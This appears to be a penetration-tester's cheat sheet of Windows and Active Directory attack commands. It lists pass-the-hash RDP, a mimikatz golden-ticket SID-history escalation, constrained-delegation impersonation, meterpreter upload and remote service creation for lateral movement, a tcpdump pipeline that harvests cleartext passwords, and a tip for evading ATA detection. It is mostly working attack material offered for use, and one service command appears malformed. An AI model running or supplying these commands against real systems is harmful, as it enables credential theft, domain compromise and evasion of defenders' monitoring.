### RDP to host and share drive with pth
`xfreerdp /v:<host> /u:user /pth:<hash> /drive:shared,/root/Desktop/folder`



### SID Hopping:

`mimikatz.exe | kerberos::golden /user:<dc>$ /krbtgt:<krbtgt ntlm hash> /domain:<currentdomain> /sid:S-1-5-21-<currentSID> /sids:S-1-5-21-<newSID>-519 /ptt`


### Use constrained delegation

`$Null = [Reflection.Assembly]::LoadWithPartialName('System.IdentityModel')`

`$Ident = New-Object System.Security.Principal.WindowsIdentity @('Administrator@TESTLAB.LOCAL')`

`$Context = $Ident.Impersonate()`

`$Context.Undo()`

### Upload to another host via meterpreter:

`upload /path/to/local/file \\\\remotemachine.com\\C$\\Windows\\Temp\\Blah`

### Make a service remotely:

`sc \\remotemachine.com\ create <servicename> binpath= c:\windows\temp\binary.sys`

### Start service:

`sc \\remotemachine.com\ create start <servicename>  `

### Dump Cleartext Creds:
`tcpdump port http or port ftp or port smtp or port imap or port pop3 -l -A | egrep -i 'pass=|pwd=|log=|login=|user=|username=|pw=|passw=|passwd=|password=|pass:|user:|username:|password:|login:|pass |user ' --color=auto --line-buffered -B20
`
### Remote sysinternals
`\\live.sysinternals.com\tools\`

###  PTH -> web 
`privilege::debug sekurlsa::pth /user:pth /ntlm:57f5f9f45e6783753407ae3a8b13b032 /domain:TEST /run:cmd.exe   `



### WINRM Shell
https://github.com/Alamot/code-snippets/blob/master/winrm/winrm_shell.rb

### Note if you're using overpassthehash use the /aes256: flag when dealing with ATA, otherwise it results in an encryption downgrade alert.